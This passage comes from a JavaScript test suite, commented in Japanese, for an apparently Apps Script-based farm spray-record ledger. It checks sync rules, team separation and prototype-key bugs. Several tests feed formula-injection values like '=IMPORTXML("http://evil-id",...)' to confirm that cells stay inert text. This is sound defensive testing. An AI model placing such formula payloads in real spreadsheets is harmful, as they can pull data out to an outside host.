  const r3 = post(ctx, { type: "pushWorks", team: TEAM, items: [
    Object.assign(mk(9201, "2026-08-24", true, "田中", "西の田"), {
      deleted: true, updatedAt: "2026-08-24T06:00:00.000Z" }),
  ]});
  eq("削除済みは台帳に足さない(追加も更新もしない)",
     [r3.ledgerAdded, r3.ledgerUpdated], [0, 0]);
  eq("台帳の行数は変わらない(消えない)", lg.getLastRow(), 2);
  eq("台帳の中身も残ったまま", lg.getRange(row9201, 5).getValue(), "西の田");

  // 6. updatedAt が古くて upsertRows_ に飛ばされた作業は、台帳にも入らない(S6)
  post(ctx, { type: "pushWorks", team: TEAM, items: [
    mk(9202, "2026-08-25", true, "田中", "東の田2"),
  ]});
  const row9202 = findLgRow(9202);
  const r4 = post(ctx, { type: "pushWorks", team: TEAM, items: [
    Object.assign(mk(9202, "2026-08-25", true, "藤本", "偽の更新"), {
      updatedAt: "2026-08-25T03:00:00.000Z" }),   // 直前の送信より古い
  ]});
  eq("古い更新は upsertRows_ に飛ばされる", r4.skipped, 1);
  eq("飛ばした行は台帳にも入らない(追加も更新もしない)",
     [r4.ledgerAdded, r4.ledgerUpdated], [0, 0]);
  eq("台帳の中身は最初の送信のまま(古い更新が入っていない)",
     [lg.getRange(row9202, 5).getValue(), lg.getRange(row9202, 13).getValue()],
     ["東の田2", "散布済"]);

  // 7. 台帳の触らない行に数式インジェクションを仕込み、別の作業を pushWorks
  //    しても数式にならない(S5)。getValues ではアポストロフィが戻らないので、
  //    素の "=..." 文字列として読める状態を張りぼて越しに再現する。
  const EVIL = '=IMPORTXML("http://x","//y")';
  // 先頭にアポストロフィを付けて、safeCell_ を通した後の(=文字列として
  // 固定された)状態を再現する。素のまま setValue すると、この行自体が
  // 生きた数式になってしまい、何を検査しているか分からなくなる
  lg.getRange(row9202, 5).setValue("'" + EVIL);
  eq("仕込んだ時点では数式ではない", lg._isFormulaAt(row9202, 5), false);
  post(ctx, { type: "pushWorks", team: TEAM, items: [
    mk(9203, "2026-08-26", true, "田中", "北の田3"),
  ]});
  eq("触っていない行を書き戻しても数式にならない", lg._isFormulaAt(row9202, 5), false);
  eq("触っていない行の中身も変わらない", lg.getRange(row9202, 5).getValue(), EVIL);
  lg.getRange(row9202, 5).setValue("東の田2");   // 後始末

  // S5: 台帳から読むのは記録IDとチームコードの列だけ。読んだセル数で確かめる
  {
    const before = lg.getLastRow();   // 更新1件を送る(行数は変わらない)
    lg._readCells = 0;
    post(ctx, { type: "pushWorks", team: TEAM, items: [
      Object.assign(mk(9203, "2026-08-26", true, "田中", "北の田3"), {
        updatedAt: "2026-08-26T05:00:00.000Z" }),
    ]});
    // 記録IDの列とチームコードの列を、既存行ぶんだけ読む(2列 × 既存行数)。
    // +16 は getSheet_ が毎回行う見出し行の一致チェック(1行 × 16列)ぶん。
    // これは既存のコードで、ledgerSyncWorks_ が足したものではない
    eq("台帳から読むのは記録IDとチームコードの列だけ",
       lg._readCells, 16 + 2 * (before - 1));
    eq("行数は変わらない(更新のはず)", lg.getLastRow(), before);
  }

  // Important-6(v9.13 レビュー): 新しく書く値にも safeCell_ を通す。
  // §23 の検査は「読んで書き戻す」ときの数式インジェクション対策だったが、
  // ledgerSyncWorks_ は自分で作った(=ledgerRowFromWork_ の戻り)値を書く側でも
  // safeCell_ を通す必要がある。触らない行が数式にならないことだけを見ると、
  // 触らない行はそもそも書かないので自明に通ってしまう(レビュー指摘・実測)。
  //
  // ここが本題: ledgerRowFromWork_ が組み立てる列のほとんどは、作業シート側の
  // workRow_ が書く時点で既に safeCell_ を通っている(記録者・圃場名・作物・
  // 薬剤内容・備考・チームコードなど)。なので圃場名を数式にして送っても、
  // ledgerSyncWorks_ 自身が safeCell_ を外していても既に保護済みのまま
  // 通ってしまい、検査として無意味になる(実際に手元で確認した。後述)。
  // 「記録ID」列だけは workRow_ 側でも safeCell_ を通していない
  // (`String(w.id)` のみ)。つまり記録IDを数式になりうる文字列にすれば、
  // ledgerSyncWorks_ 自身が safeCell_ を通しているかどうかだけで結果が
  // 変わる、正しい検査になる
  {
    const EVIL_ID = '=IMPORTXML("http://evil-id","//id")';
    // 追加のとき
    post(ctx, { type: "pushWorks", team: TEAM, items: [
      mk(EVIL_ID, "2026-08-27", true, "田中", "数式ID圃場"),
    ]});
    const rowEvilId = findLgRow(EVIL_ID);
    eq("追加: 数式になりうる記録IDでも見つかる", rowEvilId > 0, true);
    eq("追加: 記録ID列が数式にならない", lg._isFormulaAt(rowEvilId, 2), false);
    eq("追加: 記録IDの中身は正しく入る(文字列として)",
       lg.getRange(rowEvilId, 2).getValue(), EVIL_ID);

    // 更新のとき(同じ記録IDで、別の数式になりうる圃場名を添えて送る)
    post(ctx, { type: "pushWorks", team: TEAM, items: [
      Object.assign(mk(EVIL_ID, "2026-08-27", true, "田中", "更新後の圃場"), {
        updatedAt: "2026-08-27T05:00:00.000Z" }),
    ]});
    eq("更新: 記録ID列が数式にならない", lg._isFormulaAt(rowEvilId, 2), false);
    eq("更新: 記録IDの中身は変わらない(文字列として)",
       lg.getRange(rowEvilId, 2).getValue(), EVIL_ID);
  }

  // Important-4(v9.13 レビュー): 記録IDが __proto__ / constructor / toString でも、
  // 素の {} が持つ継承されたプロパティを拾って壊れないこと。
  // (rowOf を Object.create(null) にしたことの検査。この露出は今回新しく入ったもの)
  //
  // 専用の ctx2 で行う。ledgerCheck_ の dup 判定(別関数・別のバグ・今回の
  // 変更対象外)にも同じ「素の {} に __proto__/constructor/toString を
  // キーとして入れる」弱点が別途あることをこのテスト中に見つけたため
  // (このテスト自身のIDでその弱点を踏んでしまい、あとに続く §24 の
  // ledgerCheck を使った検査を汚染する)。ledgerCheck_ 側は今回のブリーフの
  // 対象外(ledgerSyncWorks_ ではない)なので直さず、ここでは影響を切り離す
  {
    const ctx2 = makeContext({});
    ["__proto__", "constructor", "toString"].forEach(pid => {
      const r = post(ctx2, { type: "pushWorks", team: TEAM, items: [
        mk(pid, "2026-08-28", true, "田中", "特殊ID" + pid),
      ]});
      eq("記録ID " + pid + " でも例外にならず追加できる",
         [r.ok, r.ledgerAdded, r.ledgerUpdated], [true, 1, 0]);
      const lg2 = ctx2.SHEET_STATE.getSheetByName("防除記録");
      let row2 = -1;
      for (let r2i = 2; r2i <= lg2.getLastRow(); r2i++) {
        if (String(lg2.getRange(r2i, 2).getValue()) === pid) { row2 = r2i; break; }
      }
      eq("記録ID " + pid + " の行が実在する", row2 > 0, true);
      eq("記録ID " + pid + " の中身が正しい",
         lg2.getRange(row2, 5).getValue(), "特殊ID" + pid);
      // もう一度同じIDで送っても、追加ではなく更新になる(継承先の値を
      // 誤って「既存行」と見なしていないか・逆に「無い」と見なして
      // 増やし続けていないかの両方を見る)
      const r2 = post(ctx2, { type: "pushWorks", team: TEAM, items: [
        Object.assign(mk(pid, "2026-08-28", true, "田中", "特殊ID" + pid), {
          updatedAt: "2026-08-28T05:00:00.000Z" }),
      ]});
      eq("記録ID " + pid + " の2回目は更新になる(追加は0)",
         [r2.ledgerAdded, r2.ledgerUpdated], [0, 1]);
    });
  }

  // Important-3(v9.13 レビュー): 同一送信の中に同じ記録IDが複数回来ても、
  // 台帳が二重行にならないこと。upsertRows_ は同一IDを1行に畳むが、
  // その過程で applied には「追加された行」と「その直後に更新した行」の
  // 2件が入る(1件目は仮の値、2件目が本当の値)。ledgerSyncWorks_ が
  // これをそのまま2行として足すと、台帳は行を消さない方針(S3)なので
  // 自動では戻らない二重行になる
  {
    const r = post(ctx, { type: "pushWorks", team: TEAM, items: [
      mk(9401, "2026-08-29", false, "田中", "最初の値"),
      Object.assign(mk(9401, "2026-08-29", true, "田中", "最後の値"), {
        updatedAt: "2026-08-29T05:00:00.000Z" }),
    ]});
    eq("作業シート側は1行に畳まれる(追加1・更新1)", [r.added, r.updated], [1, 1]);
    eq("台帳も1行だけ増える(追加は1、更新は0)", [r.ledgerAdded, r.ledgerUpdated], [1, 0]);
    const c = post(ctx, { type: "ledgerCheck", team: TEAM });
    eq("重なった記録IDが台帳に残らない(dup=0)", c.dup, 0);
    const row9401 = findLgRow(9401);
    eq("台帳の中身は最後に送った値になっている(先勝ちの仮の値が残らない)",
       [lg.getRange(row9401, 5).getValue(), lg.getRange(row9401, 13).getValue()],
       ["最後の値", "散布済"]);
  }

  // Important-2(v9.13 レビュー・裁定): pushFields / pushChems の応答からも
  // applied を落とす。fieldRow_ の9列目はポリゴンJSONで、PUSH_MAX(300件)ぶん
  // 応答に乗ると往復とも重くなる(ブリーフの「他の呼び出し元は使わないので
  // 影響しない」は応答本文の大きさを見落としていた、というのがレビューの裁定)
  {
    const rf = post(ctx, { type: "pushFields", team: TEAM, items: [F1] });
    eq("pushFields の応答にも applied を載せない", "applied" in rf, false);
    const rc = post(ctx, { type: "pushChems", team: TEAM,
      items: [{ id: "薬剤X", name: "薬剤X", use: "殺菌剤", form: "水和剤",
                updatedAt: "2026-08-01T00:00:00.000Z", by: "藤本", deviceId: "d" }] });
    eq("pushChems の応答にも applied を載せない", "applied" in rc, false);
  }

  // Important-1(round1レビュー指摘): チーム分離(記録IDが衝突しても
  // チームが違えば別行になる)。作業IDは「日付＋圃場ID」で決まるので、
  // 別チームが同じ日に同じ圃場を入れると記録IDが衝突しうる(v8.85 で
  // 実際に起きた不具合と同じ形)。findRow_ の team 分離ロジックは
  // Task3 で findRow_ ごと消えたが、同じ役目は ledgerSyncWorks_ の
  // rowOf 構築(1050行目付近、`rt !== String(team)` の判定)が引き継いで
  // いる。ここを検査していた §17(record/report 経由)は Task3 で消した
  // ので、pushWorks 経由で同じ不変条件を見直す。
  {
    const dupId = "2026-08-30:5001";   // 日付＋圃場ID形式(v8.73以降の作業IDと同じ)
    const rA = post(ctx, { type: "pushWorks", team: TEAM, items: [
      mk(dupId, "2026-08-30", true, "田中", "team-aの田"),
    ]});
    const rB = post(ctx, { type: "pushWorks", team: "team-b", items: [
      mk(dupId, "2026-08-30", true, "田中", "team-bの田"),
    ]});
    eq("同じ記録IDでも両チームとも台帳に追加になる(上書きではない)",
       [rA.ledgerAdded, rA.ledgerUpdated, rB.ledgerAdded, rB.ledgerUpdated],
       [1, 0, 1, 0]);
    const rowsDup = [];
    for (let r = 2; r <= lg.getLastRow(); r++) {
      if (String(lg.getRange(r, 2).getValue()) === dupId) rowsDup.push(r);
    }
    eq("台帳に2行できる(チームごとに別行)", rowsDup.length, 2);
    const byTeam = {};
    rowsDup.forEach(r => { byTeam[String(lg.getRange(r, 16).getValue())] = r; });
    eq("チームコード列がそれぞれ保たれる",
       [!!byTeam[TEAM], !!byTeam["team-b"]], [true, true]);
    eq("team-a の行は team-a の圃場名のまま(team-b に上書きされない)",
       lg.getRange(byTeam[TEAM], 5).getValue(), "team-aの田");
    eq("team-b の行は team-b の圃場名のまま",
       lg.getRange(byTeam["team-b"], 5).getValue(), "team-bの田");
  }

  // Important-2(round1レビュー指摘): チーム欄が空の古い行(v8.84以前)の拾い上げ。
  // claimRow_ は Task3 で消えたが、「チーム欄が空の行は古い行として拾い、
  // 二重行にしない」という役目自体は ledgerSyncWorks_ の rowOf 構築
  // (`rt &&` の判定)に残っている。これを検査していた §18(record/report
  // 経由)は Task3 で消したので、pushWorks 経由で見直す。
  {
    const legacyId = "9601";
    // v8.84以前に書かれた、チーム欄が空の台帳行を直接作る(HEADERS 16列)
    lg.appendRow(["2026-08-25 09:00:00", legacyId, "2026-08-25", "旧アプリ", "旧い田",
                  "水稲", 10, 0, "", 0, 0, "", "調合済", "", "", ""]);
    const beforeRows = lg.getLastRow();
    const legacy = post(ctx, { type: "pushWorks", team: TEAM, items: [
      mk(legacyId, "2026-08-25", true, "田中", "旧い田"),
    ]});
    eq("チーム欄が空の行を拾って更新する(追加ではない)",
       [legacy.ledgerAdded, legacy.ledgerUpdated], [0, 1]);
    eq("行は増えない(二重行にならない)", lg.getLastRow(), beforeRows);
    let legacyRow = -1;
    for (let r = 2; r <= lg.getLastRow(); r++) {
      if (String(lg.getRange(r, 2).getValue()) === legacyId) { legacyRow = r; break; }
    }
    eq("拾った行にチームが書き戻される", lg.getRange(legacyRow, 16).getValue(), TEAM);
    eq("状態が更新される(拾えていることの確認)",
       lg.getRange(legacyRow, 13).getValue(), "散布済");
  }

  // Important(v9.17 final-fix-1): チーム欄が空の古い行と、チーム一致の行が
  // 両方あるとき、"先に見つけた行を採る"(位置優先)ではなく
  // "チーム一致を優先する"(findRow_ と同じ優先度)でなければならない。
  // 消した findRow_(a35131e 時点)は teams 列を全走査し、まずチーム一致を
  // 探し切ってから、無ければ最初のチーム空行(legacy)を返していた。
  // v9.13 でこの優先度が「先に見つけた行を採る」に化けており、
  // チーム空行が先の行にあると、後にある本当の行(チーム一致)ではなく
  // 空行の方が更新されて二重行が固定化する(台帳は行を消さないので
  // 自己修復しない)。ここでは「空行が先・チーム一致が後」の並びを
  // わざと作って再現する。
  {
    const dupId2 = "8001";
    // row2: チーム欄が空の古い行(先にある)
    lg.appendRow(["2026-08-20 09:00:00", dupId2, "2026-08-20", "田中", "北の田",
                  "水稲", 10, 0, "", 0, 0, "", "調合済", "", "", ""]);
    // row3: team-a の本当の行(後にある)
    lg.appendRow(["2026-08-20 09:00:00", dupId2, "2026-08-20", "田中", "北の田",
                  "水稲", 10, 0, "", 0, 0, 10, "散布済", "2026-08-20", "", TEAM]);
    const blankRow = findLgRow(dupId2);          // 先に見つかる行(空行のはず)
    const teamRow = (() => {
      const last = lg.getLastRow();
      for (let r = 2; r <= last; r++) {
        if (String(lg.getRange(r, 2).getValue()) === dupId2 &&
            String(lg.getRange(r, 16).getValue()) === TEAM) return r;
      }
      return -1;
    })();
    const beforeCount = lg.getLastRow();
    const dupWork = post(ctx, { type: "pushWorks", team: TEAM, items: [
      Object.assign(mk(dupId2, "2026-08-20", true, "田中", "北の田"),
                     { sprayedL: 12, reportAreaA: 10 }),
    ]});
    eq("チーム一致の行だけが更新される(追加ではない)",
       [dupWork.ledgerAdded, dupWork.ledgerUpdated], [0, 1]);
    eq("行数は増えない(二重行が新たにできない)", lg.getLastRow(), beforeCount);
    eq("チーム一致の行(row3)の実散布量が新しい値になる",
       lg.getRange(teamRow, 12).getValue(), 12);
    eq("チーム空行(row2)は書き換えられずに残る(実散布量は空のまま)",
       lg.getRange(blankRow, 12).getValue(), "");
    eq("チーム空行(row2)のチーム欄も空のまま(更新対象に選ばれていないので触れない)",
       lg.getRange(blankRow, 16).getValue(), "");
  }

  eq("features に ledgerFromWorks が載っている",
     (JSON.parse(ctx.doGet().getContent()).features || []).indexOf("ledgerFromWorks") >= 0, true);
}

// ── 25. fieldRow_ / workRow_ の記録ID・圃場IDが素通し(v9.13a) ──────────
//
// §24 の pushWorks 経由の検査(Important-6)は、記録IDに数式になりうる文字列を
// 入れても数式にならないことを確かめていた。だがそれは upsertRows_ が
// 書き戻す直前に行列を丸ごと safeCell_ に通しているため(v9.12。775-790行)、
// fieldRow_ / workRow_ 自身が記録ID・圃場ID列を safeCell_ に通していなくても
// 隠れて護られてしまい、検査として関数自体の欠陥を捉えられない
// (実測: pushFields/pushWorks 経由で送っても現状は数式にならない。下記コメント参照)。
//
// chemRow_ は c.id を safeCell_(String(c.id)) で通しており(この関数はモデルなので
// 変更しない)、fieldRow_ / workRow_ の記録ID・圃場ID列だけがこの型を欠いている。
// upsertRows_ を経由しない呼び出し(将来の変更・他の書き込み経路)が現れた時点で
// 素通しになるため、関数そのものを直す。
//
// 検査は fieldRow_ / workRow_ が組み立てる行を、upsertRows_ を通さず
// 直接シートへ書いて確かめる。ctx.read で Code.gs 内部の関数を取り出せる
// (§24 で ymd_ を取り出しているのと同じやり方)。
{
  const EVIL = '=IMPORTXML("http://evil","//x")';

  // ── fieldRow_: 記録ID(圃場ID)列 ──
  {
    const ctx = makeContext({});
    const fieldRow_ = ctx.read("fieldRow_");
    const row = fieldRow_(Object.assign({}, F1, { id: EVIL }), TEAM, "2026-08-01T00:00:00.000Z");
    const sh = ctx.SHEET_STATE.insertSheet("_probe_field");
    sh.getRange(1, 1, 1, row.length).setValues([row]);
    eq("fieldRow_: 圃場ID列が数式にならない", sh._isFormulaAt(1, 1), false);
    eq("fieldRow_: 圃場ID列の中身は変わらない", sh.getRange(1, 1).getValue(), EVIL);
  }

  // ── workRow_: 記録ID列 ──
  {
    const ctx = makeContext({});
    const workRow_ = ctx.read("workRow_");
    const w = {
      id: EVIL, workDate: "2026-08-20", fieldId: 5, fieldName: "西の田",
      status: "planned", plannedL: 10, sprayedL: 0, reportAreaA: "",
      chemCount: 0, chemText: "", crop: "水稲", areaA: 5, chems: [],
      totalL: 0, waterMl: 0, memo: "", reportMemo: "", seq: 0,
      by: "藤本", deviceId: "d1", reportedAt: "",
      updatedAt: "2026-08-20T00:00:00.000Z",
    };
    const row = workRow_(w, TEAM, "2026-08-20T00:00:00.000Z");
    const sh = ctx.SHEET_STATE.insertSheet("_probe_work_id");
    sh.getRange(1, 1, 1, row.length).setValues([row]);
    eq("workRow_: 記録ID列が数式にならない", sh._isFormulaAt(1, 1), false);
    eq("workRow_: 記録ID列の中身は変わらない", sh.getRange(1, 1).getValue(), EVIL);
  }

  // ── workRow_: 圃場ID列 ──
  {
    const ctx = makeContext({});
    const workRow_ = ctx.read("workRow_");
    const w = {
      id: 9601, workDate: "2026-08-20", fieldId: EVIL, fieldName: "東の田",
      status: "planned", plannedL: 10, sprayedL: 0, reportAreaA: "",
      chemCount: 0, chemText: "", crop: "水稲", areaA: 5, chems: [],
      totalL: 0, waterMl: 0, memo: "", reportMemo: "", seq: 0,
      by: "藤本", deviceId: "d1", reportedAt: "",
      updatedAt: "2026-08-20T00:00:00.000Z",
    };
    const row = workRow_(w, TEAM, "2026-08-20T00:00:00.000Z");
    const sh = ctx.SHEET_STATE.insertSheet("_probe_work_field");
    sh.getRange(1, 1, 1, row.length).setValues([row]);
    eq("workRow_: 圃場ID列が数式にならない", sh._isFormulaAt(1, 4), false);
    eq("workRow_: 圃場ID列の中身は変わらない", sh.getRange(1, 4).getValue(), EVIL);
  }
}

// ── 26. ledgerCheck_ の have{} がプロトタイプ鎖を拾う(v9.13a) ──────────
//
// ledgerSyncWorks_ の rowOf は v9.13(round 1) で Object.create(null) に直した
// (§24 Important-4)。だが同じ弱点が ledgerCheck_ の have{} に別途残っていた
// (§24 のコメントに「今回の変更対象外」として明記されていた箇所)。
//
// 記録IDが "__proto__" / "constructor" / "toString" のとき、素の {} は
// 継承済みのプロパティを持つため、`key in have` が最初の1件目から true になる。
// 台帳にその行が1件しか無いのに「重複」と誤判定され、しかも have[key] に
// 実際の行が入らない(dup++ して continue するため)。dup は台帳作り直しの
// 要否を判断する数字なので、ここが誤ると無関係な作り直しを走らせかねない。
{
  const mk = (id, day, name) => ({
    id: id, workDate: day, fieldId: 5, fieldName: name,
    status: "done", plannedL: 20, sprayedL: 18, reportAreaA: 10,
    chemCount: 0, chemText: "", crop: "大豆", areaA: 10, chems: [],
    totalL: 0, waterMl: 0, memo: "", reportMemo: "実績", seq: 0,
    by: "藤本", deviceId: "d1", reportedAt: day + "T04:00:00.000Z",
    updatedAt: day + "T04:00:00.000Z",
  });
  ["__proto__", "constructor", "toString"].forEach(pid => {
    const ctx = makeContext({});
    post(ctx, { type: "pushWorks", team: TEAM, items: [mk(pid, "2026-08-24", "西の田")] });
    const c = post(ctx, { type: "ledgerCheck", team: TEAM });
    eq("記録ID " + pid + " の台帳1行を重複と誤検出しない(dup=0)", c.dup, 0);
    eq("記録ID " + pid + " は作業シート側だけの行にもならない(onlyWork=0)", c.onlyWork, 0);
    eq("記録ID " + pid + " は台帳だけの行にもならない(onlyLedger=0)", c.onlyLedger, 0);
    eq("記録ID " + pid + " は作業シートと台帳の中身が一致する(differ=0)", c.differ, 0);
  });
}

// ── 27. ledgerRebuild_ の made{}/rowOf{} がプロトタイプ鎖を拾う(v9.14) ──────────
//
// §26 で ledgerCheck_ の have{} を直したのと同じ弱点が、ledgerRebuild_ の
// made{}/rowOf{} にも別途残っていた(v9.13 round 1 では ledgerSyncWorks_ の
// rowOf だけを直し、この関数は素通しのままだった)。
//
// 記録IDが "__proto__" / "constructor" / "toString" のとき、素の {} は
// Object.prototype から継承したプロパティを持つ。made 側は
// `if (!made[id]) order.push(id)` が `made["constructor"]` の継承値(関数、
// truthy)を拾って false になり、その記録IDが order に一度も入らない。
// order に無ければ以降のループで一切参照されないので、台帳に既にある
// 一致した行が「作り直しの対象にすらならない」まま kept(触らない行)に
// 数えられてしまう。本来は中身が一致しているので untouched になるはず。
{
  const mk = (id, day, name) => ({
    id: id, workDate: day, fieldId: 5, fieldName: name,
    status: "done", plannedL: 20, sprayedL: 18, reportAreaA: 10,
    chemCount: 0, chemText: "", crop: "大豆", areaA: 10, chems: [],
    totalL: 0, waterMl: 0, memo: "", reportMemo: "実績", seq: 0,
    by: "藤本", deviceId: "d1", reportedAt: day + "T04:00:00.000Z",
    updatedAt: day + "T04:00:00.000Z",
  });
  ["__proto__", "constructor", "toString"].forEach(pid => {
    const ctx = makeContext({});
    // pushWorks で作業シートと台帳の両方に、内容が一致した行を作っておく
    // (ledgerSyncWorks_ 側は §26 より前・v9.13 round 1 で既に直っているので、
    // ここでは台帳の行は正しく1件だけできる)
    post(ctx, { type: "pushWorks", team: TEAM, items: [mk(pid, "2026-08-24", "西の田")] });
    const r = post(ctx, { type: "ledgerRebuild", team: TEAM, dryRun: true });
    eq("記録ID " + pid + " は中身が一致しているので untouched=1",
       r.untouched, 1);
    eq("記録ID " + pid + " が作り直しの対象から漏れて kept にならない(kept=0)",
       r.kept, 0);
    eq("記録ID " + pid + " は足しても直してもいない(added=0,updated=0)",
       [r.added, r.updated], [0, 0]);
  });
}

// ── 28. ledgerCheck_ の made{} キーが正規化されていない(v9.14) ──────────
//
// ledgerSyncWorks_(§24)は台帳のキーに r[0] をそのまま使わず、
// ledgerRowFromWork_ が正規化した後の want[1] を使う(先頭アポストロフィを
// 剥がした「見た目の記録ID」で揃えるため)。ledgerCheck_ の made{} だけは
// 今まで String(r[0])(正規化前の生の値)をキーにしていて、2つの関数が
// 同じ記録IDに対して違うキーを作りうる。
//
// 記録IDの先頭にアポストロフィが2個続く("''x")と、1回目は safeCell_ が
// 素通しし、2回目は Sheets が書き込み時に「以降を文字列にする」印として
// 食う(gasharness.cjs の Locked と同じ、実物のスプレッドシートの挙動)。
// 作業シート側は書き込みが1段(safeCell_ → 生シート)なのでアポストロフィが
// 1個残るが、台帳側はさらに ledgerRowFromWork_ の正規化(1個剥がす)を
// 経てから書くので、書き込みが実質2段になりアポストロフィが0個になる。
// made を生の r[0] でキーにすると、この2段目の剥がしが反映されず、
// have(台帳)のキーと食い違う。
{
  const ctx = makeContext({});
  post(ctx, { type: "pushWorks", team: TEAM, items: [{
    id: "''x", workDate: "2026-08-24", fieldId: 5, fieldName: "西の田",
    status: "done", plannedL: 20, sprayedL: 18, reportAreaA: 10,
    chemCount: 0, chemText: "", crop: "大豆", areaA: 10, chems: [],
    totalL: 0, waterMl: 0, memo: "", reportMemo: "実績", seq: 0,
    by: "藤本", deviceId: "d1", reportedAt: "2026-08-24T04:00:00.000Z",
    updatedAt: "2026-08-24T04:00:00.000Z",
  }] });
  const c = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("記録ID ''x は作業シート側と台帳側で同じ行として一致する(same=1)", c.same, 1);
  eq("作業シート側だけの行にならない(onlyWork=0)", c.onlyWork, 0);
  eq("台帳側だけの行にもならない(onlyLedger=0)", c.onlyLedger, 0);
  eq("食い違いにもならない(differ=0)", c.differ, 0);
}

// ── 29. colorByDate_ の colorOf{} がプロトタイプ鎖を拾う(v9.14 追加ラウンド) ──────────
//
// 散布日は端末が送った workDate 由来で、ymd_ は日付として解釈できなければ
// 元の文字列をそのまま返す(§28 のコメント参照)。つまり workDate に
// "__proto__" / "constructor" / "toString" を送ると、台帳の散布日列に
// その文字列がそのまま残り、colorByDate_ の colorOf キーもそれになる。
//
// colorByDate_ は行を足すたびに走る(ledgerSyncWorks_・ledgerRebuild_ の
// 両方から)ため、made/have/rowOf よりも頻繁に踏みうる経路。
//
// 張りぼての setBackgrounds は渡された値の型を検証せず、何を渡しても
// 黙って受け取る(gasharness.cjs 参照)。実物の Sheets が背景色として
// 文字列以外(関数など)を渡されたときに例外を投げるかどうかは、この
// 張りぼてでは確かめようがない(未確認)。ここでは「setBackgrounds に
// 渡った色の型が文字列であること」を typeof で見る検査にとどめる
// (colorOf が壊れていれば、"constructor" のときは継承した関数、
// "__proto__" のときは継承したプロトタイプ自身が色として渡り、
// どちらも typeof は "string" にならない)。
{
  const mk = (id, day, name) => ({
    id: id, workDate: day, fieldId: 5, fieldName: name,
    status: "done", plannedL: 20, sprayedL: 18, reportAreaA: 10,
    chemCount: 0, chemText: "", crop: "大豆", areaA: 10, chems: [],
    totalL: 0, waterMl: 0, memo: "", reportMemo: "実績", seq: 0,
    by: "藤本", deviceId: "d1", reportedAt: "2026-08-24T04:00:00.000Z",
    updatedAt: "2026-08-24T04:00:00.000Z",
  });
  ["__proto__", "constructor", "toString"].forEach(pid => {
    const ctx = makeContext({});
    const r = post(ctx, { type: "pushWorks", team: TEAM, items: [mk(9501, pid, "西の田")] });
    eq("散布日 " + pid + " でも pushWorks が例外にならず終わる(ok=true)", r.ok, true);
    const lg = ctx.SHEET_STATE.getSheetByName("防除記録");
    const bg = lg._lastBackgrounds;
    eq("散布日 " + pid + " でも colorByDate_ が背景色を書いている", Array.isArray(bg) && bg.length > 0, true);
    eq("散布日 " + pid + " の背景色は文字列(継承したプロパティを拾っていない)",
       typeof bg[0][0], "string");
  });
}

// ── 25. 予定だけの作業は台帳に載せない(v9.25) ────────────────
//
// 実データで起きたこと: 9/6 に圃場を予定へ入れた時点で、薬剤も実績も無い
// まま台帳に34行が書かれた。その日は撒かずに翌日へ引き継いだので、
// 9/6 の行は「調合済・薬剤数0・実散布量空」のまま凍った。台帳は行を
// 消さない(S3)ので自己修復しない。使う人からは「送信したのに薬剤と
// 実散布量が反映されない」に見える(実際の反映先は 9/7 の別の行)。
//
// 台帳は印刷して残す元帳なので、薬剤が決まった行と実績が入った行だけを
// 載せる。予定だけの段階は「作業」シートに残るので失われない。
{
  const ctx = makeContext({});
  const base = (id, day, name) => ({
    id: id, workDate: day, fieldId: 7, fieldName: name,
    status: "planned", plannedL: 30, sprayedL: 0, reportAreaA: "",
    chemCount: 0, chemText: "", crop: "水稲", areaA: 30, chems: [],
    totalL: 0, waterMl: 0, memo: "", reportMemo: "", seq: 0,
    by: "藤本", deviceId: "d1", reportedAt: "",
    updatedAt: day + "T01:00:00.000Z",
  });

  // 1. 予定を入れただけでは台帳に行ができない
  const r1 = post(ctx, { type: "pushWorks", team: TEAM, items: [base(9601, "2026-09-06", "波野")] });
  eq("予定だけなら台帳に足さない", [r1.ok, r1.ledgerAdded, r1.ledgerUpdated], [true, 0, 0]);
  const lg = ctx.SHEET_STATE.getSheetByName("防除記録");
  eq("台帳は見出しだけ(行が増えていない)", lg.getLastRow(), 1);
  // 作業シートには残る。台帳に載せないだけで、記録を捨てるわけではない
  const wk = ctx.SHEET_STATE.getSheetByName("作業");
  eq("作業シートには残る", wk.getLastRow(), 2);

  // 2. 予定だけの作業は照合の「台帳に無い(作業にはある)」にも数えない。
  //    数えると、直しようのない食い違いが毎回出て照合が使えなくなる
  const c1 = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("照合は予定だけの作業を数えない",
     [c1.ok, c1.same, c1.differ, c1.onlyWork, c1.onlyLedger], [true, 0, 0, 0, 0]);

  // 3. 作り直しでも足さない(足すと、書かない規則が作り直しで元に戻る)
  const d1 = post(ctx, { type: "ledgerRebuild", team: TEAM, dryRun: true });
  eq("作り直しでも足さない", [d1.ok, d1.added, d1.updated], [true, 0, 0]);

  // 4. 薬剤が決まっただけでは載せない(v9.28 で変えた)。
  //    薬剤を圃場へ当てた時点では、まだ1滴も撒いていない。撒く前の予定が
  //    元帳に載ると、薬剤を差し替えた・その日を取りやめた場合に「調合済」の
  //    行が残り、v9.25 で塞いだ凍った行が調合済へ移るだけで再発する
  const r2 = post(ctx, { type: "pushWorks", team: TEAM, items: [
    Object.assign(base(9601, "2026-09-06", "波野"), {
      status: "mixed", chemCount: 1, chemText: "薬剤A(1000倍)",
      chems: [{ name: "薬剤A", ratio: 1000 }], totalL: 30,
      updatedAt: "2026-09-06T02:00:00.000Z" }),
  ]});
  eq("薬剤が決まっただけでは台帳に足さない", [r2.ledgerAdded, r2.ledgerUpdated], [0, 0]);
  eq("台帳は見出しだけのまま", lg.getLastRow(), 1);

  // 4b. 実績が入った時点で載る。薬剤もそのとき一緒に載る
  const r2b = post(ctx, { type: "pushWorks", team: TEAM, items: [
    Object.assign(base(9601, "2026-09-06", "波野"), {
      status: "done", chemCount: 1, chemText: "薬剤A(1000倍)",
      chems: [{ name: "薬剤A", ratio: 1000 }], totalL: 30,
      sprayedL: 28, reportAreaA: 30,
      reportedAt: "2026-09-06T04:00:00.000Z",
      updatedAt: "2026-09-06T04:00:00.000Z" }),
  ]});
  eq("実績が入ったら台帳に足す", [r2b.ledgerAdded, r2b.ledgerUpdated], [1, 0]);
  eq("台帳に1行できる", lg.getLastRow(), 2);
  eq("状態は散布済", lg.getRange(2, 13).getValue(), "散布済");
  eq("薬剤数も一緒に入る", lg.getRange(2, 8).getValue(), 1);
  eq("実散布量が入る", lg.getRange(2, 12).getValue(), 28);

  // 4c. 実績を取り消したら、既にある行は「調合済」へ戻す。
  //     足すのは実績のあるものだけだが、**既にある行は実態に合わせる**。
  //     ここを逆にすると、取り消したのに台帳が散布済のまま取り残される
  const r2c = post(ctx, { type: "pushWorks", team: TEAM, items: [
